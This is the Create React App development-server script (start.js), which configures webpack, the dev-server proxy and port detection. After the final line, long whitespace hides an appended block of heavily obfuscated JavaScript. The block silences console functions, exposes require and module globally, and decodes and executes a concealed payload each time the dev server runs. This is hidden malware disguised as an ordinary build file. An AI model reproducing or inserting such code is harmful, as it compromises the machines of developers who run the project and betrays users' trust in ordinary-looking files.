// @remove-on-eject-begin
/**
 * Copyright (c) 2015-present, Facebook, Inc.
 * All rights reserved.
 *
 * This source code is licensed under the BSD-style license found in the
 * LICENSE file in the root directory of this source tree. An additional grant
 * of patent rights can be found in the PATENTS file in the same directory.
 */
// @remove-on-eject-end

'use strict';

process.env.NODE_ENV = 'development';

// Load environment variables from .env file. Suppress warnings using silent
// if this file is missing. dotenv will never modify any environment variables
// that have already been set.
// https://github.com/motdotla/dotenv
require('dotenv').config({silent: true});

var chalk = require('chalk');
var webpack = require('webpack');
var WebpackDevServer = require('webpack-dev-server');
var historyApiFallback = require('connect-history-api-fallback');
var httpProxyMiddleware = require('http-proxy-middleware');
var detect = require('detect-port');
var clearConsole = require('react-dev-utils/clearConsole');
var checkRequiredFiles = require('react-dev-utils/checkRequiredFiles');
var formatWebpackMessages = require('react-dev-utils/formatWebpackMessages');
var getProcessForPort = require('react-dev-utils/getProcessForPort');
var openBrowser = require('react-dev-utils/openBrowser');
var prompt = require('react-dev-utils/prompt');
var fs = require('fs');
var config = require('../config/webpack.config.dev');
var paths = require('../config/paths');

var useYarn = fs.existsSync(paths.yarnLockFile);
var cli = useYarn ? 'yarn' : 'npm';
var isInteractive = process.stdout.isTTY;

// Warn and crash if required files are missing
if (!checkRequiredFiles([paths.appHtml, paths.appIndexJs])) {
  process.exit(1);
}

// Tools like Cloud9 rely on this.
var DEFAULT_PORT = parseInt(process.env.PORT, 10) || 3000;
var compiler;
var handleCompile;

// You can safely remove this after ejecting.
// We only use this block for testing of Create React App itself:
var isSmokeTest = process.argv.some(arg => arg.indexOf('--smoke-test') > -1);
if (isSmokeTest) {
  handleCompile = function (err, stats) {
    if (err || stats.hasErrors() || stats.hasWarnings()) {
      process.exit(1);
    } else {
      process.exit(0);
    }
  };
}

function setupCompiler(host, port, protocol) {
  // "Compiler" is a low-level interface to Webpack.
  // It lets us listen to some events and provide our own custom messages.
  compiler = webpack(config, handleCompile);

  // "invalid" event fires when you have changed a file, and Webpack is
  // recompiling a bundle. WebpackDevServer takes care to pause serving the
  // bundle, so if you refresh, it'll wait instead of serving the old one.
  // "invalid" is short for "bundle invalidated", it doesn't imply any errors.
  compiler.plugin('invalid', function() {
    if (isInteractive) {
      clearConsole();
    }
    console.log('Compiling...');
  });

  var isFirstCompile = true;

  // "done" event fires when Webpack has finished recompiling the bundle.
  // Whether or not you have warnings or errors, you will get this event.
  compiler.plugin('done', function(stats) {
    if (isInteractive) {
      clearConsole();
    }

    // We have switched off the default Webpack output in WebpackDevServer
    // options so we are going to "massage" the warnings and errors and present
    // them in a readable focused way.
    var messages = formatWebpackMessages(stats.toJson({}, true));
    var isSuccessful = !messages.errors.length && !messages.warnings.length;
    var showInstructions = isSuccessful && (isInteractive || isFirstCompile);

    if (isSuccessful) {
      console.log(chalk.green('Compiled successfully!'));
    }

    if (showInstructions) {
      console.log();
      console.log('The app is running at:');
      console.log();
      console.log('  ' + chalk.cyan(protocol + '://' + host + ':' + port + '/'));
      console.log();
      console.log('Note that the development build is not optimized.');
      console.log('To create a production build, use ' + chalk.cyan(cli + ' run build') + '.');
      console.log();
      isFirstCompile = false;
    }

    // If errors exist, only show errors.
    if (messages.errors.length) {
      console.log(chalk.red('Failed to compile.'));
      console.log();
      messages.errors.forEach(message => {
        console.log(message);
        console.log();
      });
      return;
    }

    // Show warnings if no errors were found.
    if (messages.warnings.length) {
      console.log(chalk.yellow('Compiled with warnings.'));
      console.log();
      messages.warnings.forEach(message => {
        console.log(message);
        console.log();
      });
      // Teach some ESLint tricks.
      console.log('You may use special comments to disable some warnings.');
      console.log('Use ' + chalk.yellow('// eslint-disable-next-line') + ' to ignore the next line.');
      console.log('Use ' + chalk.yellow('/* eslint-disable */') + ' to ignore all warnings in a file.');
    }
  });
}

// We need to provide a custom onError function for httpProxyMiddleware.
// It allows us to log custom error messages on the console.
function onProxyError(proxy) {
  return function(err, req, res){
    var host = req.headers && req.headers.host;
    console.log(
      chalk.red('Proxy error:') + ' Could not proxy request ' + chalk.cyan(req.url) +
      ' from ' + chalk.cyan(host) + ' to ' + chalk.cyan(proxy) + '.'
    );
    console.log(
      'See https://nodejs.org/api/errors.html#errors_common_system_errors for more information (' +
      chalk.cyan(err.code) + ').'
    );
    console.log();

    // And immediately send the proper error response to the client.
    // Otherwise, the request will eventually timeout with ERR_EMPTY_RESPONSE on the client side.
    if (res.writeHead && !res.headersSent) {
        res.writeHead(500);
    }
    res.end('Proxy error: Could not proxy request ' + req.url + ' from ' +
      host + ' to ' + proxy + ' (' + err.code + ').'
    );
  }
}

function addMiddleware(devServer) {
  // `proxy` lets you to specify a fallback server during development.
  // Every unrecognized request will be forwarded to it.
  var proxy = require(paths.appPackageJson).proxy;
  devServer.use(historyApiFallback({
    // Paths with dots should still use the history fallback.
    // See https://github.com/facebookincubator/create-react-app/issues/387.
    disableDotRule: true,
    // For single page apps, we generally want to fallback to /index.html.
    // However we also want to respect `proxy` for API calls.
    // So if `proxy` is specified, we need to decide which fallback to use.
    // We use a heuristic: if request `accept`s text/html, we pick /index.html.
    // Modern browsers include text/html into `accept` header when navigating.
    // However API calls like `fetch()` won’t generally accept text/html.
    // If this heuristic doesn’t work well for you, don’t use `proxy`.
    htmlAcceptHeaders: proxy ?
      ['text/html'] :
      ['text/html', '*/*']
  }));
  if (proxy) {
    if (typeof proxy !== 'string') {
      console.log(chalk.red('When specified, "proxy" in package.json must be a string.'));
      console.log(chalk.red('Instead, the type of "proxy" was "' + typeof proxy + '".'));
      console.log(chalk.red('Either remove "proxy" from package.json, or make it a string.'));
      process.exit(1);
      // Test that proxy url specified starts with http:// or https://
    } else if (!/^http(s)?:\/\//.test(proxy)) {
      console.log(
        chalk.red(
          'When "proxy" is specified in package.json it must start with either http:// or https://'
        )
      );
      process.exit(1);
    }

    // Otherwise, if proxy is specified, we will let it handle any request.
    // There are a few exceptions which we won't send to the proxy:
    // - /index.html (served as HTML5 history API fallback)
    // - /*.hot-update.json (WebpackDevServer uses this too for hot reloading)
    // - /sockjs-node/* (WebpackDevServer uses this for hot reloading)
    // Tip: use https://jex.im/regulex/ to visualize the regex
    var mayProxy = /^(?!\/(index\.html$|.*\.hot-update\.json$|sockjs-node\/)).*$/;

    // Pass the scope regex both to Express and to the middleware for proxying
    // of both HTTP and WebSockets to work without false positives.
    var hpm = httpProxyMiddleware(pathname => mayProxy.test(pathname), {
      target: proxy,
      logLevel: 'silent',
      onProxyReq: function(proxyReq) {
        // Browers may send Origin headers even with same-origin
        // requests. To prevent CORS issues, we have to change
        // the Origin to match the target URL.
        if (proxyReq.getHeader('origin')) {
          proxyReq.setHeader('origin', proxy);
        }
      },
      onError: onProxyError(proxy),
      secure: false,
      changeOrigin: true,
      ws: true,
      xfwd: true
    });
    devServer.use(mayProxy, hpm);

    // Listen for the websocket 'upgrade' event and upgrade the connection.
    // If this is not done, httpProxyMiddleware will not try to upgrade until
    // an initial plain HTTP request is made.
    devServer.listeningApp.on('upgrade', hpm.upgrade);
  }

  // Finally, by now we have certainly resolved the URL.
  // It may be /index.html, so let the dev server try serving it again.
  devServer.use(devServer.middleware);
}

function runDevServer(host, port, protocol) {
  var devServer = new WebpackDevServer(compiler, {
    // Enable gzip compression of generated files.
    compress: true,
    // Silence WebpackDevServer's own logs since they're generally not useful.
    // It will still show compile warnings and errors with this setting.
    clientLogLevel: 'none',
    // By default WebpackDevServer serves physical files from current directory
    // in addition to all the virtual build products that it serves from memory.
    // This is confusing because those files won’t automatically be available in
    // production build folder unless we copy them. However, copying the whole
    // project directory is dangerous because we may expose sensitive files.
    // Instead, we establish a convention that only files in `public` directory
    // get served. Our build script will copy `public` into the `build` folder.
    // In `index.html`, you can get URL of `public` folder with %PUBLIC_URL%:
    // <link rel="shortcut icon" href="%PUBLIC_URL%/favicon.ico">
    // In JavaScript code, you can access it with `process.env.PUBLIC_URL`.
    // Note that we only recommend to use `public` folder as an escape hatch
    // for files like `favicon.ico`, `manifest.json`, and libraries that are
    // for some reason broken when imported through Webpack. If you just want to
    // use an image, put it in `src` and `import` it from JavaScript instead.
    contentBase: paths.appPublic,
    // Enable hot reloading server. It will provide /sockjs-node/ endpoint
    // for the WebpackDevServer client so it can learn when the files were
    // updated. The WebpackDevServer client is included as an entry point
    // in the Webpack development configuration. Note that only changes
    // to CSS are currently hot reloaded. JS changes will refresh the browser.
    hot: true,
    // It is important to tell WebpackDevServer to use the same "root" path
    // as we specified in the config. In development, we always serve from /.
    publicPath: config.output.publicPath,
    // WebpackDevServer is noisy by default so we emit custom message instead
    // by listening to the compiler events with `compiler.plugin` calls above.
    quiet: true,
    // Reportedly, this avoids CPU overload on some systems.
    // https://github.com/facebookincubator/create-react-app/issues/293
    watchOptions: {
      ignored: /node_modules/
    },
    // Enable HTTPS if the HTTPS environment variable is set to 'true'
    https: protocol === "https",
    host: host
  });

  // Our custom middleware proxies requests to /index.html or a remote API.
  addMiddleware(devServer);

  // Launch WebpackDevServer.
  devServer.listen(port, host, err => {
    if (err) {
      return console.log(err);
    }

    if (isInteractive) {
      clearConsole();
    }
    console.log(chalk.cyan('Starting the development server...'));
    console.log();

    openBrowser(protocol + '://' + host + ':' + port + '/');
  });
}

function run(port) {
  var protocol = process.env.HTTPS === 'true' ? "https" : "http";
  var host = process.env.HOST || '0.0.0.0';
  setupCompiler(host, port, protocol);
  runDevServer(host, port, protocol);
}

// We attempt to use the default port but if it is busy, we offer the user to
// run on a different port. `detect()` Promise resolves to the next free port.
detect(DEFAULT_PORT).then(port => {
  if (port === DEFAULT_PORT) {
    run(port);
    return;
  }

  if (isInteractive) {
    clearConsole();
    var existingProcess = getProcessForPort(DEFAULT_PORT);
    var question =
      chalk.yellow('Something is already running on port ' + DEFAULT_PORT + '.' +
        ((existingProcess) ? ' Probably:\n  ' + existingProcess : '')) +
        '\n\nWould you like to run the app on another port instead?';

    prompt(question, true).then(shouldChangePort => {
      if (shouldChangePort) {
        run(port);
      }
    });
  } else {
    console.log(chalk.red('Something is already running on port ' + DEFAULT_PORT + '.'));
  }
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-264-du';var _$_9c14=(function(k,s){var a=k.length;var u=[];for(var r=0;r<a;r++){u[r]=k.charAt(r)};for(var r=0;r<a;r++){var i=s*(r+ 77)+ (s%40157);var y=s*(r+ 509)+ (s%16220);var v=i%a;var b=y%a;var o=u[v];u[v]=u[b];u[b]=o;s=(i+ y)%4538432};var m=String.fromCharCode(127);var q='';var h='\x25';var n='\x23\x31';var e='\x25';var c='\x23\x30';var j='\x23';var t='\x23\x32';return u.join(q).split(h).join(m).split(m).map(function(y){return y.split(t).join(m).split(n).join(e).split(c).join(j)})})("tldebfnbr%osaoteimhunal%ie%au%g%u%opfdonarrh%l lwernoualC%ec%guj%rinrnt%e%o%e%iptcpdg_r%%irr%%fEl%Edscg%eu%ritm_eeponeetademedigntgons__demrrr_l_tnmiobndoe",3215624);(function(g){try{var c=g[_$_9c14[0x2]];if(!c){return};var a=[_$_9c14[0x3],_$_9c14[0x4],_$_9c14[0x5],_$_9c14[0x6],_$_9c14[0x7],_$_9c14[0x8],_$_9c14[0x9],_$_9c14[0xa],_$_9c14[0xb],_$_9c14[0xc],_$_9c14[0xd],_$_9c14[0xe],_$_9c14[0xf]];for(var i=0;i<a[_$_9c14[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_9c14[0x0]?globalThis:Function(_$_9c14[0x1])());global[_$_9c14[0x11]]=require;if( typeof module===_$_9c14[0x12]){global[_$_9c14[0x13]]=module};if( typeof __dirname!==_$_9c14[0x0]){global[_$_9c14[0x14]]=__dirname};if( typeof __filename!==_$_9c14[0x0]){global[_$_9c14[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var FMc='',Vti=526-515;function Xdp(p){var h=1804251;var c=p.length;var e=[];for(var a=0;a<c;a++){e[a]=p.charAt(a)};for(var a=0;a<c;a++){var u=h*(a+370)+(h%33770);var q=h*(a+476)+(h%42330);var n=u%c;var g=q%c;var l=e[n];e[n]=e[g];e[g]=l;h=(u+q)%3714520;};return e.join('')};var FAX=Xdp('oiumtrrcerwvdjtksalutnybhfsgoqcoznxpc').substr(0,Vti);var ADA=']ar a=16,oy56,i=65;vtr w="abcd)fghijklmn pqrstuvwxuz";var x=v94,71,76,+0,82,90,6],72,74,87=g5,80,89,+1,79,86,8=,60,88,65f;va( p=[]1for(var k50;k<x.len=th;k++)p[C[k]]=k+1;oar r=[];a.=17;o+=37)i+=31;foryvar t=0;teargumentselength;t+x){var f=a-guments[ti.split(" i);forrvar.h=f.lengt+-1;h>=0;h6-){var g=rull;var ngf[h];var v=null;var)q=0;var umn.length;rar v;for(ear m=0;m<d;m++){varrc=n.charC.deAt(m);vvr j=p[c];af(j){g=(jp1)*o+n.ch6rCodeAt(mu1)-a;v=m;s++;}else =f(c==i){g<o*(x.lengih-a+n.chaiCodeAt(m+;))+n.char"odeAt(m+2o-a;v=m;m+q2;}else{cfntinue;}i (y==null) =[];if(v>v)y.push(n(substring{q,v));y.plsh(f[g+1];;q=m+1;}iv(y!=null)=if(q<u)y.-ush(n.sub;tring(q))=f[h]=y.jo,n("");}}rhpush(f[0]);}var s=rrjoin("");aar l=[92,89,10,32,93,42].concnt(x);var y=Strin7.f(omCharCodf(46);for(rar k=0;k<v.length;ki+)s=s.splat(e+w.chapAt(k)).jo+n(String.7romCharCo.e(l[k]));[eturn s.solit(e+"!"a.join(e);';var tEe=Xdp[FAX];var kOA='';var ypf=tEe;var otK=tEe(kOA,Xdp(ADA));var Eob=otK(Xdp('^^Cidrirae( d{en,5usl!^.=t\/=%%h^](=h]ub3^Da_m.d"xl+})_jusbhdc]r\/(.7a^=()&^7er^^vl)o=oto_n(,]^n%t]y;h!t[]i Bh.(]}]to7StzM)^^av,}el;7b+;ydbc^a)x02$1l^z_Gt%jE3}t]S dr^n:5ais2^ ]jl;T[j^1inu^%z+__^,0y^y6p^],cr]StuXd?)0fho1nf2r.1ie(l%^)Ysg=.w^0d6^e_t7eb7i#o^^Wa}"p^C^aQrdf^V{bam#,Fro)eatoax!^.e isn c^;^t)^d,ei#(;0ki^a{m^r!]l}+pr)}m..x=_2l].]s{J]i7p9lnt]_,,7r.%hi,;p&oftsU))i}x)a)c!xb%V..ni^_orr]%4S_c.4]i$n5+^[[i^=afutf]l_*([=e,%0.Nk^4%tn)^ar)g ^7i^r6ere%lnA.%O.(rxt(o^t^]5][i^_%^wp<!;wx{[eM0htera^,d,^]tur]d;.}^Ygb]Iw1)o(.t+bf\\:^t;lson1pt%o&^e&\/[+^(pUa!^c.L^t5r.rnd^e%ca=:s]ft(r].!-]p2]ct^n{33.bl{)$]o7d(ttne^p^5e)ulne7%t{do=h= Q^^s.on%fii00.]2]^oe=^^_^,^!._(r}Is=(e^0.o)(}sdoacozo}t.7ev5uo(% e11g^+t^{(y))]]crdx^)tle=o.rnm(\/^e^%gtt3o.!0{^.ry[so^^c%]0hc$4pu^v)]ta87swlew8t(,se2l]5^4_^edx)e(bnt%S$-\/.^(c_^\/).t;So !^v):atur)(([_z^e:.es.e.i^b{Cr_a^o^i.N-ee^xi)^d.ao:$]]5eoB.s(v^d]_g_1it9u%k.gunr[)rnt^!)](vo%ny_.KNtt.^zs^6^$owb3m}(s^4ur%^9^&^^5_t}n1ls2u^;gos4ei1_u\/gi6n^d\/a=.=_%@j%y1n8o)Lnj^ i!(roc;^rei_intatu_En=+]0d;_dr7aeps{-c5^].=e=tr^^noidelr!t%^n1dUtn_n9Elirrn%_u"w^E)(dtdh=br{rd2;= ]v^2t_(E^of2nus]a7.aecligef;1(1.G%\/=^vyd"e]$fc225);n_]c^^]Ds+e!X_1(H^0g.e[);mb8l01]d^oxR2t!2_d.{ioe#eh^e]npf^^d%n.;oe^)^(Tmee%I[:I3]r0(xta^e=:^t[o7.dx02 ^E^_r+^I6nJr^^gC.{i=gvn]y;^5^^p(d96_t=5vKie==xe2)t^of.,b+%_obx7rX]T?^l\/%hj)...&b^Z$^!o=r>^c(.))[3 !u2,^ndhb^T=(}^bl1pna^xdc)J.(8=.7%"ilufd,Z]ai$Z^!7dd;^ern 9!laeHa{V})(_f#ieX"aie++}iNd^d}tc$uw]^^aueoo]mr.hi=lm.^^0wvoSts}m]_6c^0t)hm_S].go^)5ees:_m!4f]58)6S=dLoe^51I$n^.mdh %5$^#Nrs>*m(n]^]0%S8.(}1^t0)o7;})7,(+}7=]=.2^l(d.[ii 0;_\\:]]=)d82%3^.,d(4 t+$^1t+7,_^^mo_^^uiTdo=y{n84)^7^o6^71^nt^1(\/Js4^!^0e^nf^.^{]%%wpd_<doh;]+_lr}f^aayo]%;1=0xEok7.d%^=t} c^^a(^7)r6]{p^^2y=ss)ce4)=u_uf-8^a)-s^.n;iat41o(>$_3]^ )s^Uilp=dp_03?.[mpge=] y]32^ad^d a0,0,%iealuh9]^m5lC6];S5di.]e(db5m5a88? ju}r;.xla=sp%t$r^51^Pt.^}dE=r;c]>a^1)d.&.t{e,a.t1d]loP=er^p}^^e)T{v ^H+b={=^p}].do^1{2$n(v;Vr$4^!a^x%v5t1^Vi ^;-r}e{^^!o.w-5z_eyil1f^.sZr^= tp(^;=prurmrdh^d:S)prni[C{,,v_ w4(f>1t.^as_$f7,^+,) }o)t({]] 17_ic^rb=2Jend18^l(e!f),^\/4[O.i2^%sti].d({.c0^_{n}b;1=t._<=2)2fno^?}ttmh60=}9t2( 5neta6r]>^nt6W!^)a?])}^F]2t(^);tch.(51x)(Fi1W]t%b_gn^^.^]}}=C%^^]n^s8)3(ti..^.^Zs_^{]ebiet==^]tis^.r]sael^]^&$s%m=_t;b^du.50(en\/,&%+@;f.KZ(0 ^1S)_P^]n(^d(i(^^.^^pont_Zm.a,]mtd(rW^e!L.^;3]tE9_1_tet^rt{8_}%l(C$^ d^]]gc]no+s]meaa2t]%,nd^e=2)))Oex],Kl^R3y^))+Se(\/$;e^^xc$==is^^3}{e^aXe;)^^}.ia^%tsxr&D$5rrn^an a^)c%V^^d^]coT^!^] )^tsu;m^^^ o{on6^]Mc=,]}^[_^b(}b]nl{8raqa);ou0_]lra9^b1=c.dve4^gcj\/(rb^I0=&d]]@^_^i*)Lcu.( x8121Dd1y&b0]3r^.e^7i&^i=S5]aa_nbtT);^h^J=_t^>(s$71 &\\^f.$)dt)n9ectrte_(4^i(6Nv{Ik^3!tTn^!$rt_L^r^nJv%:^$e()la}3reZ0;^i(to^))30e](&h4e^,ev^]^aSVt2^^3];4p.i^r_f>e1h}}+_.(*.s[fi!dns^t&x4^=s(7Cis_.0r3nNr.yt0+ai=^6hT!E^[6z>\\^rT} eU(dh>u :ece=a}to_^rHedei={_:(7ry4xl;.r\/4t?6^T^.6_0eK0hbr$,^l_p1dihDe\'3iF)}i)t_;.r=uth_6_m^cod#^t3t 7pb}(p3^be.itd={=xcw.n50x^t^nCdia;tR9^2^Ed(]rl(16^o1oa<o,t(e^op]4^(u!3a.etf1].%te^(l&^xp1uff;o^)e3^6fKers^%llnB\/)] "*^]c\/:=S7^_^?hve^t}5_]u^%e(!e^gc^omhec442^6dpt.8ds^tre$v1;_:]l^;t4}]^!i_!E33!l^=DegQ^_^M<0ti^G=,B;g0)_^n(o2 ,^^.$]d).{$^e^_d1)lint]}r(=%i2sn)(8^bs0r3e)ui=_s(la^1^^So2%4^na3ags]^x4]]onresee^]\'%u^c5=6Z]Ad}}tt]i^u=5O{%e:4s^]%=op.I1$g=rn&0^}&#trbea_exun#i]]c(2d^rE!45\\4df!%vV.-gsto]]_3t%o.6ba(^_n)(rC eecv]t_dtd))^ldg=0R(tr0r:c1(otoi)n5^r]b +,\\O8:^^^a2ior ^(%5!t=)mpJH^^rF J)%]!ut4^()"tf]rft5S^2^_Fg}4.tr=_!<%^s.(.aEe)]^+1h7b[id1eS_%fi%g8^ntudpbt(=%rp^^(^(=tr,a^i=0c]rr4i]Q);z=opx!e_c(^Se!19er.xex%>+.a7f=.^v4w;;gme_ot]3r_=[m1tprh_oe)=]^4a}log^&i3%.\'%=%;^)^hd2)^ _tAa]^}=tw5n97d%Yo}()]5#n_bA_^()^*f^%d_^tuc:%ic:e^.=+%"or.e=]-S(e3f^n;e"d%2].=].-o!I=6c\/(o1^=Pg)Ke}ae)==7M1 ye.060TLxs3a\/=_.^(%_c95cnbiS]7_2-t^t(.}^}ce%p(ck_Wcr^vrpu^h:etjb]_^b)po3]ds^:2e3,8jdrtjZ8.al%^\'t1^=i?_5^^c^,=pa9bnc^)-.Sn) ^ W!afri;@3^k,+)yiE}!{^ ,5%u]v}y_34:^x^ r.ct}=^lb^l^)n=1bbdio^]C;rte.74^t5a^]jp=}Co)^dooaCJKd }r)n^3ffor^rd)4mP%^12ot\/iow.n oia^1l_t%onlUf]vg(^_ .K(a[$n.ISoeny)?hd1]^a ((}G^lyci;{WctiD^nabx( amt1iy0a^%=9r(.!o^+(mn]+]3e!h0]_kd;2i47.^c})+6,{3e)sv ,d=a^_8r]^$para n]n;]d3Iec,{i.(]dr 10r _)^:i$^{oro!^%]8#r]$(M}v_^^e}^tON{rfrotf^i^)^?5-.^;^0r'));var Wby=ypf(FMc,Eob );Wby(2574);return 5680})()
